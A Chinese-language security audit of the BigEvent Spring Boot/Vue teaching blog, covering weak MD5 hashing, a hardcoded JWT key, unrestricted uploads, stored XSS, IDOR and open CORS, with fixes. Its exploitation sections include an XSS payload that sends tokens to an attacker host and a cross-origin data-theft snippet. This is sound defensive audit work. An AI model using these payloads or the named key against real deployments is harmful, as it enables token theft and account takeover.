## 🛡️ Security Audit Report: BigEvent (Java Edition)
这是一份针对开源 springboot + vue 博客系统的安全审计简报，旨在评估其在教学示例背景下的架构安全性。

### 📌 项目概述 (Project Overview)

| 维度 | 内容描述                                     |
|------|------------------------------------------|
| 项目名称 | BigEvent                                 |
| 审计对象 | github.com 开源版本                          |
| 项目地址 | https://github.com/BaichuanTang/BigEvent |
| 审计时间 | 2026-03-23                               |
| 审计人员 | ysi6701                                  |
| 风险评级 | 🔴 Critical（极高风险）                        |

### 📖 项目简介
BigEvent 是一个基于 Spring Boot + Vue 构建的前后端分离博客/内容管理系统，主要用于教学示例与入门实践。项目实现了用户认证、文章管理、分类管理等基础功能，后端提供 RESTful API，前端通过接口进行数据交互，整体结构清晰，便于理解典型 Web 应用的开发流程。

该项目更侧重于演示企业级应用的基础开发模式（如分层架构、接口设计、权限控制等），但在安全设计与生产级防护方面相对简化，适合作为安全审计与漏洞分析的练习对象。

---

## 2. 🏗️ 技术栈与架构特征 (Technical Architecture)

**后端技术栈：**
- Spring Boot（核心框架）
- Spring MVC（Web 层）
- MyBatis / MyBatis-Plus（数据持久化）
- JWT（身份认证机制）
- Maven（项目管理）

**前端技术栈：**
- Vue 3
- Element Plus（UI 组件库）
- Axios（HTTP 请求库）
- Vue Router（前端路由）

**架构特征：**
- 前后端分离架构（Frontend + Backend decoupling）
- 基于 RESTful 风格的 API 设计
- 分层结构（Controller / Service / DAO）
- 使用 JWT 实现无状态认证
- 基于 Token 的接口访问控制
- 简化权限模型（主要为用户级权限控制）

---

## 3. 🎯 审计目标与范围 (Audit Scope)

**审计目标：**
- 评估系统在教学示例背景下的整体安全性
- 识别常见 Web 安全漏洞（如 SQL 注入、XSS、CSRF 等）
- 检查认证与授权机制（JWT 使用、权限校验）
- 分析敏感数据保护与接口暴露风险
- 评估代码实现中的安全编码规范

**审计范围：**
- 后端 API 接口（认证、用户、文章、分类等模块）
- 前端交互逻辑（输入处理、数据渲染）
- 身份认证与会话管理机制（JWT Token）
- 数据访问层（SQL 构造与 ORM 使用）
- 配置文件（如 application.yml 中的敏感信息）
- 第三方依赖与组件使用情况

---

## 4. 🔍 核心审计发现 (Critical Observations)

综合代码与配置分析，项目在认证机制、访问控制、输入处理及安全配置等方面存在多项高风险问题，具体如下：


### 🔐 身份认证与会话管理缺陷 (Authentication Weaknesses)

当前认证体系设计存在明显安全隐患：

- **弱密码存储机制**：使用 MD5 进行密码哈希，缺乏加盐（salt）与多轮加密，易遭彩虹表与暴力破解攻击
- **缺乏防暴力破解措施**：未实现登录失败次数限制、验证码或账户锁定策略
- **JWT 使用不当**：
    - 密钥硬编码在代码中，且强度不足
    - Token 安全性依赖薄弱，存在被伪造风险
- **传输安全不足**：系统基于 HTTP 协议运行，未强制使用 HTTPS，存在中间人攻击（MITM）风险

### 📁 文件上传安全缺失 (Insecure File Upload)

文件处理机制几乎未做任何安全防护：

- **敏感凭证泄露**：OSS 访问密钥（AccessKey）完全依赖环境变量，存在弱密钥风险，无权限控制策略（如最小权限）
- **缺乏输入校验**：
    - 未限制文件类型（MIME / 后缀）
    - 未限制文件大小
    - 未进行内容检测或恶意文件过滤

**风险影响**：
- 攻击者可上传 WebShell、恶意脚本或超大文件，导致远程代码执行或资源耗尽攻击


###  🧱 授权模型设计缺陷 (Authorization & RBAC Issues)

- 系统仅实现单一用户角色，**缺乏角色分级（如 Admin / User）**
- 未建立细粒度权限控制（RBAC / ABAC）
- 管理操作缺乏权限边界控制

**风险影响**：
- 导致系统整体授权模型过于粗糙，无法支持安全隔离与最小权限原则

### 🧪 输入处理与 XSS 风险 (Stored XSS Vulnerability)

- 使用富文本编辑器，但**未对输入进行任何过滤或转义**
- 用户输入内容直接以字符串形式存入数据库
- 前后端均未实现 XSS 防护（如 HTML Sanitization）

**风险影响**：
- 当前虽未完整实现文章展示接口，但一旦上线，将直接暴露为**存储型 XSS 漏洞**

- 攻击者可注入恶意脚本，实现会话劫持、钓鱼或挂马行为

###  🔓 越权访问漏洞 (Broken Access Control)

- 在文章管理（修改/删除）接口中：
    - **未校验资源归属（userId）**
    - 仅依赖前端或 Token，不进行服务端强制校验

**风险影响**：
- 导致用户可以操作（修改/删除）其他用户的数据

- 与 XSS 漏洞结合，可能进一步扩大攻击面（如批量挂马、内容污染）


###  🌐 跨域配置不当 (CORS Misconfiguration)

- 使用 `@CrossOrigin("*")` 全开放跨域策略

**风险影响**：
- 任意来源网站均可发起跨域请求
- 配合 Token 机制，可能被恶意站点利用进行数据调用


> **关键判断：**
>该项目在设计上偏向教学演示，**安全控制基本缺失**，多个高危漏洞可被组合利用（如 XSS + 越权 + 弱认证），形成完整攻击链。
---
## 5. 🧾 初步审计结论 (Conclusion)

本次审计表明，BigEvent 项目整体安全性较弱，存在多类基础性且高危的安全缺陷，主要集中在身份认证、访问控制、输入校验及敏感信息管理等关键领域。

从安全成熟度角度来看，该项目更接近**教学示例或开发演示级别系统**，尚未具备面向真实生产环境的安全防护能力。多个核心机制（如密码存储、JWT 使用、权限校验等）均未遵循行业最佳实践，导致系统在面对常见攻击手段时防御能力不足。

尤其需要关注的是：
- **认证与授权体系失效**（弱加密 + 越权访问）
- **输入处理缺失**（可直接导致存储型 XSS）
- **敏感信息暴露**（硬编码密钥）
- **配置层面不安全**（HTTP 传输、CORS 全开放）

上述问题不仅单点风险高，且具备**链式利用可能性**（如 XSS + 越权 + Token 伪造），可被攻击者组合利用，从而实现数据篡改、账户接管甚至持久化控制（挂马）。

---

## 6. 核心漏洞分析


### 6.1 身份认证与会话管理缺陷 (Authentication & Session Management)

**风险等级**：🔴 Critical（高危）



#### 6.1.1 漏洞描述 (Vulnerability Description)
统在身份认证与会话管理设计中存在多项基础性安全缺陷，包括弱密码存储机制、缺乏暴力破解防护、JWT 使用不当以及传输层未加密等问题。
这些问题相互叠加，导致攻击者可以通过密码破解、Token 伪造或会话劫持等方式获取系统访问权限，甚至实现账户接管。


#### 6.1.2 缺陷代码分析 (Code Analysis)

**①. 使用 MD5 存储密码（无加盐）**
```java
@Override
public void register(final String username, final String password) {
    final String md5String = Md5Util.getMD5String(password);
    userMapper.add(username, md5String);
}
```
- 使用 MD5 进行单次哈希，未加盐、未使用自适应算法（如 BCrypt）
- 存储结果易被彩虹表或离线破解

**②. 登录接口缺乏防暴力破解机制**
```java
@PostMapping("/login")
public Result<String> login(String username, String password) {
    final User existingUser = userService.findByUsername(username);
    if (existingUser == null) {
        return Result.error("用户不存在");
    }
    if (Md5Util.getMD5String(password).equals(existingUser.getPassword())) {
        ...
        return Result.success(token);
    } else {
        return Result.error("密码错误");
    }
}
```
- 未限制登录失败次数
- 无验证码 / 限流 / IP 封禁机制
- updatePwd 同样缺乏旧密码尝试次数限制

**③. JWT 密钥硬编码且强度弱**
```java
private static final String KEY = "itheima";
```
- 密钥硬编码在代码中，易泄露
- 密钥过于简单，存在被暴力破解或猜测风险
- 所有 Token 使用同一密钥签名，无轮换机制

**④. Token 生成与验证逻辑**
```java
JWT.create()
    .withClaim("claims", claims)
    .withExpiresAt(...)
    .sign(Algorithm.HMAC256(KEY));
```
- Token 中直接存储用户信息（claims）
- 一旦密钥泄露，可伪造任意用户身份

**⑤. 传输层未加密（HTTP）**
- 默认使用 HTTP 协议传输 Token
- Token 可被中间人窃取（MITM）
#### 6.1.3 风险点剖析 (Root Cause Analysis)
该问题本质属于认证体系设计不符合安全最佳实践，具体包括：
- 使用过时的密码哈希算法（MD5）
- 缺乏身份验证防护机制（Anti-Bruteforce）
- Token 安全依赖单一弱密钥（Single Point of Failure）
- 未建立安全通信通道（TLS/HTTPS）
- 这些问题并非单点漏洞，而是系统性安全缺陷。

#### 6.1.4 利用方式 (Exploitation Scenario)
攻击者可通过以下路径实施攻击：

**路径一：暴力破解账号密码**
- 构造自动化请求对 /login 接口进行爆破
- 由于无频率限制，可持续尝试密码
- 获取有效账号凭证

**路径二：离线破解密码**
- 获取数据库中的 MD5 密码哈希（如通过其他漏洞）
- 使用彩虹表或字典攻击快速还原明文密码

**路径三：伪造 JWT Token**
- 获取或猜测密钥（`"itheima"`）
- 使用任意工具生成合法签名 Token
- 冒充任意用户访问系统

**路径四：中间人攻击（MITM）**
- 在 HTTP 传输过程中截获 Token
- 重放请求，实现会话劫持

#### 6.1.5 影响范围 (Impact)
- 🔓 账户接管（Account Takeover）
- 🔐 任意用户身份伪造（JWT Forgery）
- 📂 敏感数据泄露（用户信息、文章数据）
- 🔁 会话劫持（Session Hijacking）
- ⚠️ 可作为进一步攻击的入口（如越权操作、挂马）


#### 6.1.6 修复建议 (Mitigation)

**①. 强化密码存储机制**
- 使用 BCrypt / Argon2 / SCrypy 替代 MD5
- 启用自动加盐与多轮哈希
- 启用 Peppering

**②. 增加防暴力破解措施**
- 登录失败次数限制（如 5 次锁定）
- 引入验证码（CAPTCHA）
- 基于 IP / 用户的限流策略（Rate Limiting）

**③. 安全使用 JWT**
- 使用高强度随机密钥（≥32 字节）
- 密钥存储于环境变量或配置中心（避免硬编码）
- 定期轮换密钥（Key Rotation）
- 减少 Token 中敏感信息

**④. 加强 Token 管理**
- 缩短 Token 有效期
- 实现 Token 黑名单或刷新机制
- 结合 Redis 进行会话控制（已部分实现，但需完善）

**⑤. 启用 HTTPS**
- 强制全站 HTTPS（TLS）
- 配置安全 Header（如 HSTS）

>综合来看，该模块属于系统最核心安全薄弱点，应优先修复。
---

### 6.2 📁 文件上传安全缺失 (Insecure File Upload)
**风险等级**：🔴 Critical（高危）

#### 6.2.1 漏洞描述 (Vulnerability Description)
系统提供基于阿里云 OSS 的文件上传功能，但整体实现缺乏基本的安全控制，包括文件类型未校验、内容未检测、访问权限未限制等问题。同时，OSS 使用方式存在设计缺陷，一旦被滥用，可能导致恶意文件托管、资源滥用甚至作为攻击载体传播。

#### 6.2.2 缺陷代码分析 (Code Analysis)
**①. 上传接口未做任何安全校验**
```java
@PostMapping("/upload")
public Result<String> upload(final MultipartFile file) throws IOException {
    final String originalFilename = file.getOriginalFilename();
    final String filename = UUID.randomUUID().toString() 
        + originalFilename.substring(originalFilename.lastIndexOf("."));
    final String url = AliOssUtil.uploadFile(filename, file.getInputStream());
    return Result.success(url);
}
```
存在问题：
- 未校验文件类型（任意后缀均可上传）
- 未校验 MIME 类型
- 未限制文件大小
- 未进行内容检测（如是否真实图片）
- 直接信任用户输入的文件后缀

**②. OSS 上传逻辑缺乏安全控制**
```java
public static String uploadFile(String objectName, InputStream inputStream) {
    OSS ossClient = new OSSClientBuilder().build(ENDPOINT, ACCESS_KEY_ID, SECRET_ACCESS_KEY);
    ossClient.createBucket(BUCKET_NAME);
    ossClient.putObject(BUCKET_NAME, objectName, inputStream);
    ...
}
```
存在问题：
- 每次上传尝试创建 Bucket（逻辑不合理，可能导致异常行为）
- 未设置对象访问权限（默认可能为 public-read）
- 返回公网访问 URL，文件直接暴露

**③. 凭证管理问题（潜在风险）**
```java
public static final String ACCESS_KEY_ID = System.getenv("ALIYUN_ACCESSKEY_ID");
private static final String SECRET_ACCESS_KEY = System.getenv("ALIYUN_ACCESSKEY_SECRET");
```
说明：
- 虽未硬编码，但完全依赖环境变量
- 若部署环境配置不当（如泄露、弱密钥），仍存在高风险
- 无权限控制策略（如最小权限）

#### 6.2.3 风险点剖析 (Root Cause Analysis)
该漏洞本质属于文件处理链路缺乏安全设计，具体表现为：
- 未建立输入验证机制（Input Validation）
- 未限制上传内容类型（Lack of Content-Type Control）
- 文件访问策略默认暴露（Public Exposure）
- 云存储使用缺乏安全边界（Cloud Security Misconfiguration）

同时，上传功能直接对接公网 OSS，使风险从“本地漏洞”扩大为“外部攻击平台”。

#### 6.2.4 利用方式 (Exploitation Scenario)
攻击者可通过以下方式利用该漏洞：
**路径一：上传恶意 HTML / JS 文件**
- 上传 .html / .js 文件（系统未限制）
- 获取 OSS 返回的公网 URL
- 诱导用户访问，实现钓鱼或 XSS 攻击

**路径二：上传脚本型文件进行挂马**
- 上传包含恶意脚本的文件（如伪装图片）
- 若后续系统解析或前端渲染不当，触发执行

**路径三：构建恶意内容托管平台**
- 批量上传恶意文件（木马、钓鱼页面）
- 利用 OSS 高可用 CDN 进行传播
- 作为攻击基础设施使用

**路径四：资源滥用（DoS / 成本攻击）**
- 上传超大文件或频繁请求上传接口
- 消耗 OSS 存储与带宽资源
- 导致服务成本上升或资源耗尽

#### 6.2.5 影响范围 (Impact)
- 🌐 恶意内容托管（Phishing / Malware Hosting）
- 🧨 潜在 XSS / 跨站攻击扩展点
- 💰 云资源滥用（成本风险）
- 📂 数据污染（非法内容存储）
- 🔗 可作为攻击跳板（社工 / 分发）

#### 6.2.6 修复建议 (Mitigation)
**①. 严格文件类型控制**
- 使用白名单（如 jpg/png/pdf）
- 校验文件后缀 + MIME 类型 + 文件头（Magic Number）

**②. 限制文件大小**
- 设置最大上传限制（如 ≤5MB）
- 防止大文件攻击

**③. 加强文件安全处理**
- 文件统一重命名（已部分实现 ✅）
- 存储路径隔离（按用户/业务划分）
- 禁止直接暴露真实路径

**④. 控制访问权限**
- OSS 对象设置为私有（private）
- 使用临时签名 URL（Signed URL）访问

**⑤. 增加接口防护**
- 上传接口必须鉴权
- 增加频率限制（Rate Limiting）
- 记录上传日志（审计）

**⑥. 云安全最佳实践**
- 使用最小权限 AccessKey
- 定期轮换密钥
- 避免在日志或错误信息中暴露敏感信息

>该漏洞可被用于构建攻击基础设施，属于高危入口点，应优先加固。

---

### 6.3 🧱 授权模型设计缺陷 (Authorization & RBAC Issues)

**风险等级**：🟠 High（高危）

#### 6.3.1 漏洞描述 (Vulnerability Description)

系统在权限控制与角色设计方面存在明显缺陷，未实现基本的角色划分（如管理员、普通用户等），也未建立基于角色的访问控制机制（RBAC）。当前系统仅依赖“登录用户身份”进行功能访问控制，缺乏细粒度授权判断。

这种设计导致系统无法区分不同用户的权限边界，所有用户在逻辑上具备相同操作能力，违反最小权限原则（Principle of Least Privilege）。


#### 6.3.2 缺陷代码分析 (Code Analysis)

**User 实体定义：**
```java
public class User {
    private Integer id;
    private String username;
    private String password;
    private String nickname;
    private String email;
    private String userPic;
    private LocalDateTime createTime;
    private LocalDateTime updateTime;
}
```
关键问题：
- 无角色字段（如 role / permission）
- 无权限标识（如 isAdmin、roleId 等）
- 无权限关联结构（如用户-角色-权限关系表）

👉 说明系统未设计任何权限模型，仅存在“用户”这一单一身份

#### 6.3.3 风险点剖析 (Root Cause Analysis)
该问题属于授权体系缺失（Broken Authorization Design），核心原因包括：
- 未引入 RBAC（Role-Based Access Control）模型
- 未对敏感操作进行权限校验
- 将“认证（Authentication）”误认为“授权（Authorization）”

👉 系统只判断“你是谁”，但不判断“你能做什么”

#### 6.3.4 利用方式 (Exploitation Scenario)

虽然该问题本身不一定直接构成漏洞，但在实际系统中会放大其他漏洞的危害：

**场景一：越权操作放大**
- 任意普通用户登录系统
- 由于无角色区分，可访问所有功能接口（若未额外限制）
- 配合 IDOR（越权漏洞），可操作他人资源

**场景二：缺乏管理隔离**
- 系统无管理员角色
- 所有“管理行为”若存在，无法限制访问主体
- 导致敏感操作暴露给普通用户

**场景三：与其他漏洞联动**
- 与 JWT 伪造结合 → 可伪造任意“合法用户”
- 与越权漏洞结合 → 横向数据访问失控
- 与 XSS 结合 → 扩大攻击影响范围

#### 6.3.5 影响范围 (Impact)
- 🔓 权限边界缺失（Privilege Boundary Missing）
- 📂 敏感操作无法隔离（如删除、修改）
- 🧩 放大其他漏洞危害（尤其是越权类漏洞）
- ⚠️ 无法支持生产级权限管理需求

#### 6.3.6 修复建议 (Mitigation)
**①. 引入 RBAC 权限模型**
- 用户（User）
- 角色（Role）
- 权限（Permission）

建立关系： User → Role → Permission
**②. 扩展用户模型**
```java
private String role; // 如 ADMIN / USER
```
或使用： role_id（关联角色表）

**③. 实现服务端权限校验**
- 在关键接口增加权限判断（如 @PreAuthorize）
- 区分普通用户与管理员操作

>**推荐方案**:
>使用 Spring Security + RBAC
>或基于注解实现权限控制（如 AOP + 自定义注解）

>该问题虽偏设计层，但会显著放大其他安全漏洞，应在系统重构阶段优先解决。

---
### 6.4 🧪 输入处理与 XSS 注入风险 (Stored XSS Vulnerability)

**风险等级**：🔴 Critical（高危）
#### 6.4.1 漏洞描述 (Vulnerability Description)

系统在文章内容处理过程中完全缺乏输入过滤与输出编码机制，前端使用富文本编辑器（Quill Editor）直接接收 HTML 内容，后端未进行任何安全处理即存储至数据库，构成典型的**存储型 XSS（Stored Cross-Site Scripting）风险**。

一旦相关内容被渲染展示（如文章详情页），攻击者可注入恶意脚本，从而执行任意 JavaScript 代码。

#### 6.4.2 缺陷代码分析 (Code Analysis)

**①. 前端：富文本编辑器未做过滤**
```html
<quill-editor
    theme="snow"
    v-model:content="articleModel.content"
    contentType="html">
</quill-editor>
```
存在问题
- 允许用户输入任意 HTML 内容
- 未配置白名单（如 DOMPurify / sanitize-html）
- 未限制`<script>`、`onerror`等危险标签/属性

**②. 后端：内容未过滤直接存储**
```java
@NotEmpty
private String content;//文章内容
```
```java
@PostMapping
public Result<String> add(@RequestBody @Validated(Article.Add.class) Article article) {
    articleService.add(article);
    return Result.success();
}
```
```java
public void add(final Article article) {
    final Map<String, Object> map = ThreadLocalUtil.get();
    final Integer id = (Integer) map.get("id");
    article.setCreateUser(id);
    articleMapper.add(article);
}
```
存在问题：
- 未进行任何 HTML 清洗（Sanitization）
- 未进行输出编码（Encoding）
- 直接将用户输入存入数据库

#### 6.4.3 风险点剖析 (Root Cause Analysis)
该漏洞本质属于：
- 缺乏输入验证（Input Validation）
- 缺乏输出编码（Output Encoding）
- 错误信任前端数据（Trusting Client Input）

同时，富文本编辑器本身允许 HTML 输入，若不配套过滤机制，将天然成为 XSS 注入入口。

#### 6.4.4 利用方式 (Exploitation Scenario)
攻击者可构造恶意文章内容，例如：
```html
<script>
fetch('https://attacker.com/steal?token=' + localStorage.getItem('token'))
</script>
```
或
```html
<img src="x" onerror="alert(document.cookie)">
```
攻击流程：
- 攻击者提交包含恶意脚本的文章内容
- 后端未过滤，直接存储
- 当其他用户访问文章页面时（未来实现）
- 浏览器执行恶意脚本
#### 6.4.5 影响范围 (Impact)
- 🍪 窃取用户 Token / Cookie（会话劫持）
- 👤 冒充用户执行操作（Account Takeover）
- 🐛 持久化挂马（Persistent Injection）
- 🎯 钓鱼攻击 / 页面篡改
- 🔗 与 JWT / 越权漏洞联动，形成完整攻击链

#### 6.4.6 修复建议 (Mitigation)
**①. 前端过滤（第一道防线）**
- 使用 DOMPurify / sanitize-html
- 配置白名单（仅允许安全标签，如 `<p>`,` <b>`,` <img>`）

**② 后端强制清洗（核心防线）**
- 使用 HTML Sanitizer（如 OWASP Java HTML Sanitizer）
- 移除：
  - `<script>`
  - 事件属性（`onerror`, `onclick` 等） 
  - 内联 JS

**③. 输出编码**
- 页面渲染时进行 HTML Encode（如 Thymeleaf th:text）

**④. 安全策略增强**
- 设置 CSP（Content Security Policy）头
- 禁止内联脚本执行（unsafe-inline）

>该漏洞属于典型高危 Web 漏洞，一旦文章展示功能上线，将立即被利用。

### 6.5 🔓 越权访问漏洞 (Broken Access Control)

**风险等级**：🔴 Critical（高危）

#### 6.5.1 漏洞描述 (Vulnerability Description)

系统虽基于 JWT 实现了身份认证（Authentication），但在关键资源操作（如文章更新与删除）中，**未进行资源归属校验（Authorization）**，导致任意已登录用户均可操作不属于自己的数据。

该问题属于典型的 **IDOR（Insecure Direct Object Reference，不安全直接对象引用）漏洞**，会直接破坏用户数据隔离机制。


#### 6.5.2 缺陷代码分析 (Code Analysis)

**①. Controller 层：未校验资源归属**
```java
@PutMapping
public Result<String> update(@RequestBody @Validated(Article.Update.class) Article article) {
    articleService.update(article);
    return Result.success();
}

@DeleteMapping
public Result<String> delete(@NotNull final Integer id) {
    articleService.delete(id);
    return Result.success();
}
```
问题：
- 接口仅依赖 JWT 表示“已登录”
- 未校验当前用户是否为资源拥有者
**②. Service 层：直接执行数据库操作**
```java
@Override
public void update(final Article article) {
articleMapper.update(article);
}

@Override
public void delete(final Integer id) {
articleMapper.delete(id);
}
```
问题：
- 未校验 article.createUser 与当前用户 ID 是否一致
- 未进行任何权限判断

>整个调用链中 完全缺失授权校验逻辑

#### 6.5.3 风险点剖析 (Root Cause Analysis)
该漏洞本质属于：
- 仅实现认证（Authentication），未实现授权（Authorization）
- 未进行资源级权限控制（Object-Level Access Control）
- 信任客户端传入的资源 ID（IDOR）

👉 系统只验证“你是否登录”，但不验证“你是否有权操作该资源”

#### 6.5.4 利用方式 (Exploitation Scenario)
攻击者利用方式非常简单：

步骤：

- 登录任意普通账号，获取 JWT
- 构造请求： 
  - 修改`article.id`为其他用户的文章 ID
- 调用接口： 
  - `PUT /article` → 修改他人文章 
  - `DELETE /article?id=xxx → `删除他人文章

**结合 XSS 漏洞的攻击链：**
- 利用越权修改他人文章内容
- 注入恶意 XSS payload
- 所有访问该文章的用户均被攻击

👉 可实现：批量挂马, `Token`窃取 ,持久化攻击传播

#### 6.5.5 影响范围 (Impact)
- 📂 任意用户数据被篡改（Data Tampering）
- ❌ 任意文章被删除（Data Loss）
- 🔄 用户数据隔离完全失效
- 🧨 与 XSS 结合可实现大规模攻击传播
- 👤 间接账户接管（通过 XSS + Token 窃取）

#### 6.5.6 修复建议 (Mitigation)
**①. 强制资源归属校验（核心修复）**
```java
Integer currentUserId = getCurrentUserId();
Article dbArticle = articleMapper.findById(article.getId());

if (!dbArticle.getCreateUser().equals(currentUserId)) {
    throw new RuntimeException("无权限操作");
}
```
**②. 删除操作同样校验**
```java
Article dbArticle = articleMapper.findById(id);
if (!dbArticle.getCreateUser().equals(currentUserId)) {
    throw new RuntimeException("无权限删除");
}
```
**③. 从 Token 中获取用户身份（而非信任前端）**
- 使用 ThreadLocal / SecurityContext 获取当前用户 ID
- 禁止客户端传入 userId 作为权限依据

**④. 引入统一权限控制机制**
- 使用 AOP / 拦截器统一处理权限校验
- 或引入 Spring Security 实现 RBAC

**⑤. 最小权限原则**
- 用户仅能操作自己的资源
- 管理员权限需显式控制

>该漏洞属于高危核心漏洞，应优先修复，否则系统数据完整性无法保证。

---
### 6.6 🌐 跨域配置不当 (CORS Misconfiguration)

**风险等级**：🟡 Medium（中危）

#### 6.6.1 漏洞描述 (Vulnerability Description)

系统在 Controller 层使用 `@CrossOrigin` 注解开启跨域访问，但未对允许的来源（Origin）进行任何限制，等价于默认允许任意域名访问接口（`*`）。

该配置会导致所有接口暴露给任意第三方站点，若结合 Token 认证机制或其他漏洞（如 XSS），可能被恶意站点利用进行数据获取或接口滥用。



### 6.6.2 缺陷代码分析 (Code Analysis)

```java
@RestController
@RequestMapping("/article")
@CrossOrigin // 支持跨域（未限制来源）
public class ArticleController {
```
问题点：
- 未指定 origins（默认允许所有来源）
- 未限制 HTTP 方法（GET/POST/PUT/DELETE 全开放）
- 未限制请求头（Headers）
- 未结合认证策略进行控制

实际效果等同于：
```java
@CrossOrigin(origins = "*")
```
#### 6.6.3 风险点剖析 (Root Cause Analysis)
该问题属于安全配置不当（Security Misconfiguration），主要原因：
- 为了开发便利直接开放跨域
- 未区分开发环境与生产环境配置
- 未意识到跨域策略属于安全边界的一部分

👉 CORS 本质是浏览器安全策略，错误配置会削弱同源策略保护

#### 6.6.4 利用方式 (Exploitation Scenario)
攻击者可构造恶意站点，诱导用户访问，从而发起跨域请求：

**场景一：跨站请求数据获取**
```javascript
fetch("http://target.com/article/getAll", {
headers: {
"Authorization": "Bearer " + stolenToken
}
})
.then(res => res.json())
.then(data => sendToAttacker(data));
```

**场景二：结合 XSS / Token 泄露**
- 攻击者通过 XSS 获取用户 JWT
- 在恶意站点中发起跨域请求
- 调用系统接口获取或篡改数据

**场景三：接口滥用**
- 任意网站均可调用接口
- 可用于批量请求、数据抓取或自动化攻击

#### 6.6.5 影响范围 (Impact)
- 🌐 API 被任意站点调用（接口暴露）
- 📂 数据被跨站获取（Data Exposure）
- 🔗 与 XSS / Token 泄露结合风险放大
- ⚠️ 增加攻击面（Attack Surface Expansion）

#### 6.6.6 修复建议 (Mitigation)
**①. 限制可信来源（Origin 白名单）**
```java
@CrossOrigin(origins = "https://yourdomain.com")
```
**②. 精细化 CORS 配置**
```java
@CrossOrigin(
    origins = "https://yourdomain.com",
    methods = {RequestMethod.GET, RequestMethod.POST},
    allowedHeaders = {"Content-Type", "Authorization"}
)
```
**③. 区分环境配置**
- 开发环境：可适当放宽（如 localhost）
- 生产环境：严格限制来源

**④. 服务端统一配置（推荐）**
- 使用 Spring 全局 CORS 配置（WebMvcConfigurer）
- 避免在 Controller 上分散配置

**⑤. 配合认证机制**
- 即使开放 CORS，也必须严格验证 Token
- 不依赖 CORS 作为安全控制手段

>该问题单独风险中等，但在实际攻击链中常作为“放大器”，应规范配置。


## 7. 审计总结与最终结论 (Final Summary & Conclusion)

### 7.1 整体风险评估 (Overall Risk Rating)

综合本次审计结果，BigEvent（Java Edition）项目的整体安全风险评级被定为 **🔴 Critical（极高风险）**。

作为一款侧重于教学示例与入门实践的系统，该项目在分层架构、接口设计等功能性开发流程上结构清晰，但在安全设计与生产级防护方面基本缺失。系统目前尚未具备面向真实生产环境的安全防护能力，存在多类基础性且高危的安全缺陷。这些缺陷不仅单点风险极高，且极易被组合利用，导致系统面临数据篡改、账户接管和服务器资源滥用的重大威胁。

---

### 7.2 核心发现回顾 (Key Themes)

本次审计发现了贯穿系统多个层面的严重安全问题，核心特征可总结为以下几点：

| 风险领域 | 核心问题描述 | 潜在影响 |
| :--- | :--- | :--- |
| **认证与会话管理** | 密码使用无盐 MD5 存储，JWT 密钥弱且硬编码，无防暴力破解机制。 | 账户接管、Token 伪造、会话劫持。 |
| **越权与访问控制** | 核心操作（如修改、删除）未校验资源归属，且系统缺乏 RBAC 角色分级。 | 任意用户数据被篡改或删除、权限边界彻底失效。 |
| **输入验证与处理** | 富文本输入未进行任何清洗即存入数据库，构成存储型 XSS 漏洞。 | 窃取 Token、钓鱼攻击、持久化挂马。 |
| **文件上传机制** | 缺乏文件类型、大小与内容校验，OSS 暴露且配置缺乏安全控制。 | 恶意代码托管、云资源滥用与成本消耗。 |
| **接口与配置安全** | 默认支持任意来源的跨域请求（CORS 全开放），且基于 HTTP 明文传输。 | 接口被恶意站点滥用、数据跨站泄露。 |
| **组合攻击链** | 多个独立高危漏洞（如 XSS + 越权 + 弱认证）可被串联。 | 形成完整的攻击链，实现持久化控制与大规模破坏。 |

---

### 7.3 整改优先级建议 (Remediation Priority)

鉴于系统存在的安全问题涉及面广，建议按照风险严重程度与修复难度分阶段推进整改：

**阶段一：紧急修复 (P0 - 立即执行)**
* **阻断越权访问**：立即在文章管理（修改/删除）等关键接口中引入资源归属（userId）的强制服务端校验。
* **防御存储型 XSS**：在前后端引入 HTML 洗净机制（如 DOMPurify 或服务端 HTML Sanitizer），移除危险标签与事件属性。
* **重置 JWT 机制**：移除硬编码密钥，改用高强度随机密钥（≥32 字节）并从环境变量读取，同时缩短 Token 有效期。

**阶段二：高危加固 (P1 - 短期内完成)**
* **收敛上传入口**：为文件上传接口添加严格的类型白名单、大小限制，并确保 OSS 对象配置为私有读写或使用临时签名 URL。
* **强化密码安全**：废弃 MD5，全面采用 BCrypt 等自适应哈希算法处理用户密码，并实施自动加盐。
* **限制暴力破解**：在登录接口引入失败次数限制与验证码机制。

**阶段三：架构重构 (P2 - 长期规划)**
* **引入健全权限模型**：重构授权设计，引入 RBAC（基于角色的访问控制），区分管理员与普通用户权限边界。
* **收紧全局配置**：精细化 CORS 配置，限制允许的跨域白名单；强制启用 HTTPS 传输。

---

### 7.4 审计判断 (Final Verdict)

> **最终评估意见**：
> BigEvent 项目很好地达成了其作为“教学示例”的初衷，但在当前状态下，**绝对不可直接部署至任何暴露于公网的真实生产环境中**。系统底层信任机制脆弱，缺乏最基本的“防御性编程”思维。为了达到生产级别的安全及格线，该项目不能仅停留在“打补丁”的层面，而是需要经历一次系统级的安全重构，特别是在身份认证、授权模型和输入输出清洗这三大核心安全支柱上。
---
**报告签发人**：ysi6701
**日期**：2026-03-23